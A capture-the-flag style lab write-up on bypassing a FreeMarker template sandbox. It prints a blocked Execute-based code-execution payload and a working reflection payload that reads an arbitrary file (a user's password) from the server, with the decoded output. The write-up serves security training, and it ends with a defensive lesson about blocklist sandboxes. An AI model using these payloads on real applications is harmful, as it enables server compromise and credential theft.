# Lab 6 — Server-side template injection in a sandboxed environment

**Level:** EXPERT | **Status:** Solved

## The twist

Same engine as Lab 3 — **FreeMarker** — but this time wrapped in a sandbox specifically meant to block the exact `?new`-based RCE trick used there. The lab's own description calls it a "poorly implemented sandbox," which is the real tell: the defense has a genuine, narrow gap rather than being airtight.

## The injection point

Same template-editing feature as Lab 3/Lab 5, logged in as `content-manager`.

## Fingerprinting the sandbox

1. `${7*7}` still evaluated to `49` — confirmed basic evaluation still works.
2. Reused the exact Lab 3 payload, `${"freemarker.template.utility.Execute"?new()("id")}` — this time it was explicitly blocked, with a full error:
   ```
   FreeMarker template error (...): Instantiating freemarker.template.utility.Execute is not allowed in the template for security reasons.
   ...
   at freemarker.core._MessageUtil.newInstantiatingClassNotAllowedException(...)
   at freemarker.core.TemplateClassResolver$2.resolve(...)
   at freemarker.core.NewBI$ConstructorFunction.<init>(...)
   ```
   The stack trace pins down exactly *how* the sandbox works: it's a blocklist of specific class names wired into FreeMarker's own `?new` built-in (`NewBI`) via `TemplateClassResolver` — not a genuine isolation boundary. `Execute` is explicitly denied, but nothing stops reaching Java functionality through a route that never calls `?new` at all.

## Finding the bypass (used the lab's official Solution — genuine documented research, not a derivable probe)

1. The template already has access to a `product` object placed there by the app. `.getClass()` is an ordinary `Object` method — available on *any* Java object, with nothing to sandbox, since it was never constructed via `?new` in the first place.
2. From there, pure reflection with no further instantiation needed:
   - `.getProtectionDomain().getCodeSource().getLocation()` — walks from the class to a URL describing where its code was loaded from.
   - `.toURI().resolve('/home/carlos/my_password.txt')` — hijacks that URL purely as a *base* to resolve an arbitrary absolute path against, landing on the real target file instead.
   - `.toURL().openStream().readAllBytes()` — opens and reads the file via standard Java I/O, none of which was ever covered by the `?new` blocklist.
   - `?join(" ")` — FreeMarker's own syntax to join the resulting byte array into a space-separated string for display.

Full payload:
```
${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}
```

Output came back as decimal ASCII codepoints (`103 48 116 110 49 104 115 121 122 100 56 118 111 49 102 99 105 98 121 54`), converted by hand to the real password string and submitted via the lab's "Submit solution" flow to solve it.

## General lesson

A sandbox that only restricts one specific mechanism (here, FreeMarker's `?new` class-instantiation path) can be worthless if the engine exposes *any other* route to the same underlying platform's object model. Before trusting that a sandbox holds, ask whether there's a way to reach a real, already-existing object (via an ordinary method like `.getClass()`) rather than going through the blocked API to create a new one — reflection from an object you never had to construct sidesteps a blocklist entirely, since the block was only ever watching the construction step.

---

[All SSTI labs](./README.md) · [← Lab 5](./lab-05.md) · [Lab 7 →](./lab-07.md)

